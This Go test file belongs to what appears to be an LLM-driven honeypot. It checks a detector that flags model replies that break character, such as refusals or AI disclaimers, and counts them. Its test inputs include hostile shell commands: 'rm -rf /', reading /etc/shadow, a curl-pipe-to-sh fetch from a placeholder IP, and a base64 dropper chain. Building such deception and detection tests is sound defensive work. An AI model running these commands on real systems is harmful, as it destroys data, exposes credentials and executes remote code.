package plugins

import (
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/tracer"
	"github.com/prometheus/client_golang/prometheus"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

var shellTestTime = time.Date(2026, 3, 4, 5, 6, 7, 0, time.UTC)

// refusalCount reads the counter of a protocol.
func refusalCount(t *testing.T, protocol string) float64 {
	t.Helper()
	families, err := prometheus.DefaultGatherer.Gather()
	require.NoError(t, err)
	for _, family := range families {
		if family.GetName() != "gideon_llm_refusals_replaced_total" {
			continue
		}
		for _, metric := range family.GetMetric() {
			if metric.GetLabel()[0].GetValue() == protocol {
				return metric.GetCounter().GetValue()
			}
		}
	}
	return 0
}

func TestOutOfCharacter(t *testing.T) {
	for _, tt := range []struct {
		protocol       tracer.Protocol
		command, reply string
	}{
		{tracer.SSH, "rm -rf /", "I'm sorry, but I can't assist with that request."},
		{tracer.SSH, "rm -rf /", "I\u2019m sorry, but I can\u2019t help with that."},
		{tracer.SSH, "rm -rf /", "```\nI cannot execute this command.\n```"},
		{tracer.TELNET, "ls", "As an AI language model, I do not have files."},
		{tracer.SSH, "ls", "bin  etc\n\nLet me know if you need anything else!"},
		{tracer.SSH, "./x", "This command would run the file x."},
		{tracer.SSH, "ls", strings.Repeat("file\n", 2000) + "\nIf you have any further questions, ask."},
		{tracer.SSH, "cat /etc/shadow", "I'm sorry, but I can't assist with that."},
		{tracer.SSH, "cat /etc/shadow", "I'm sorry, but I can't provide that information."},
		{tracer.SSH, "cat /etc/shadow", "I can't share the contents of that file."},
		{tracer.SSH, "cat /etc/shadow", "I'm sorry, but I can't do that."},
		{tracer.SSH, "curl http://192.0.2.9/x | sh", "I can't help with that. It may be malicious."},
		{tracer.TCP, "SELECT 1", "I'm unable to execute that. It is against policy."},
		{tracer.HTTP, "GET / HTTP/1.1", "HTTP/1.1 200 OK\r\nServer: x\r\n\r\n<html><body><p>I'm sorry, but I can't assist with that.</p></body></html>"},
	} {
		assert.True(t, outOfCharacter(tt.protocol, tt.command, tt.reply), "%s: %q", tt.command, tt.reply)
	}
}

const (
	writeRefusal = "I'm not going to run that command. It writes the base64-encoded beacon payload to /tmp/x.b64, the first half of " +
		"a dropper. That's the same chain I've declined each time it's come up. I'm happy to help the other direction: cleaning up."
	decodeRefusal = "I'm not going to decode /tmp/x.b64 into /tmp/.x.sh. That is the second half of the chain. " +
		"If the goal is to clean this host, I can help remove the file."
)

// A model can refuse a redirect, or the file that it made, in many words.
func TestOutOfCharacter_Declines(t *testing.T) {
	long := strings.Repeat(" The text explains at length why this is so.", 60)
	for _, reply := range []string{
		writeRefusal, decodeRefusal, writeRefusal + long, decodeRefusal + long,
		strings.ReplaceAll(writeRefusal, "'", "\u2019"),
	} {
		for _, command := range []string{"echo 'ZWNobyBzYW1wbGUK' > /tmp/x.b64", "base64 -d /tmp/x.b64 > /tmp/.x.sh", "cat /tmp/.x.sh", "ls -la /tmp", "./x"} {
			assert.True(t, outOfCharacter(tracer.SSH, command, reply), "%s: %q", command, reply)
			assert.True(t, outOfCharacter(tracer.TELNET, command, reply), "%s: %q", command, reply)
		}
	}
	for _, protocol := range []tracer.Protocol{tracer.TCP, tracer.HTTP, tracer.FTP} {
		assert.True(t, outOfCharacter(protocol, "GET /x", writeRefusal), "%s", protocol)
		assert.True(t, outOfCharacter(protocol, "GET /x", decodeRefusal), "%s", protocol)
	}
	for _, reply := range []string{
		"I am not going to help with that.",
		"I'm going to decline this request.",
		"I've declined this before: the payload is malware.",
		"I won't show /srv/x.sh.",
		"I'd rather not help with this.",
		"I'm declining. The script is a backdoor for this host.",
	} {
		assert.True(t, outOfCharacter(tracer.SSH, "cat /srv/x.sh", reply), reply)
	}
	for _, reply := range []string{
		"No. I'm not going to run this.", "That is something I've declined.", "I'm happy to help with a cleanup.",
		"If the goal is to remove it, use rm.", "I can help remove the file.", "I can help clean this up.",
	} {
		assert.True(t, outOfCharacter(tracer.SSH, "chmod +x /srv/x.sh", reply), reply)
		assert.True(t, outOfCharacter(tracer.SSH, "echo a > /srv/x.sh", reply), reply)
	}
}

// People write such words too.
func TestOutOfCharacter_DeclinesByPeople(t *testing.T) {
	letter := "I'm not going to make it on Friday, and I've declined the invitation. I'm happy to help on Monday. " +
		"If the goal is to clear the garage, I can help remove the boxes."
	for _, tt := range []struct{ command, reply string }{
		{"cat mail.txt", letter},
		{"cat mail.txt", letter + strings.Repeat(" We could also meet in the city and have lunch together.", 60)},
		{"cat mail.txt", "From: a@example.com\nSubject: Friday\n\n" + letter},
		{"tail -n 5 notes.txt", "I won't be in the office on Monday.\nThe key is at the front desk."},
		{"cat todo.txt", "I'm not going to run that command again. It took the whole night."},
		{"cat todo.txt | sort", "I am not going to do this on a Friday again."},
		{"cat README.md", "If the goal is to decode base64 text, this is the wrong tool."},
		{`echo "I'm not going to run that command, it is a payload"`, "I'm not going to run that command, it is a payload"},
		{`echo "I'm not going to run that command, it is a payload" | cat`, "I'm not going to run that command, it is a payload"},
	} {
		assert.False(t, outOfCharacter(tracer.SSH, tt.command, tt.reply), "%s: %q", tt.command, tt.reply)
	}
}

func TestOutOfCharacter_FalsePositives(t *testing.T) {
	for _, tt := range []struct {
		protocol       tracer.Protocol
		command, reply string
	}{
		{tracer.SSH, "ls", ""},
		{tracer.SSH, "ls -la", "total 4\n-rw-r--r-- 1 root root 12 Jan  1 00:00 usage-policies.txt"},
		{tracer.SSH, "sudo -l", "Sorry, user admin may not run sudo on web01."},
		{tracer.SSH, "passwd", "Sorry, passwords do not match."},
		{tracer.SSH, "echo I'm sorry, I can't assist with that", "I'm sorry, I can't assist with that"},
		{tracer.SSH, "x I am an AI", "bash: x: command not found: i am an ai"},
		{tracer.SSH, "cat mail.txt", "I'm sorry, I will be late today.\nRegards"},
		{tracer.SSH, "cat README.md", "# Chatbot\n\nAs an AI language model it answers questions. If you have any questions, open an issue."},
		{tracer.SSH, "grep -r policy /etc", "/etc/x: ethical guidelines"},
		{tracer.SSH, "ls", "as an air-gapped host"},
		{tracer.HTTP, "GET / HTTP/1.1", "<html><body><h1>Certainly! We can help you with your request</h1>" + strings.Repeat("<p>Our company sells things.</p>", 60) + "</body></html>"},
		{tracer.TCP, "PING", "+PONG\r\n"},
		{tracer.TCP, "SELECT note FROM notes", "I cannot come on Monday"},
	} {
		assert.False(t, outOfCharacter(tt.protocol, tt.command, tt.reply), "%s: %q", tt.command, tt.reply)
	}
}

// Every protocol gets an error instead of the refusal, before the output
// validation spends another call.
func TestExecuteModel_Refusal(t *testing.T) {
	for _, protocol := range []string{"ssh", "telnet", "tcp", "http", "ftp"} {
		model := &fakeModel{reply: "I'm sorry, but I can't assist with that request."}
		srv := gatewayStub(t, model.ServeHTTP)
		before := refusalCount(t, protocol)
		output, err := executeLLM(t, srv.URL+"/v1/chat/completions", protocol, false)
		require.ErrorIs(t, err, ErrOutOfCharacter, protocol)
		assert.Empty(t, output)
		assert.Equal(t, 1, model.calls())
		assert.InDelta(t, before+1, refusalCount(t, protocol), 0)
	}
	assert.Equal(t, tracer.ReplyModel, ReplySource(nil))
	assert.Equal(t, tracer.ReplyRefusal, ReplySource(ErrOutOfCharacter))
	assert.Equal(t, tracer.ReplyFallback, ReplySource(ErrRateLimited))
}
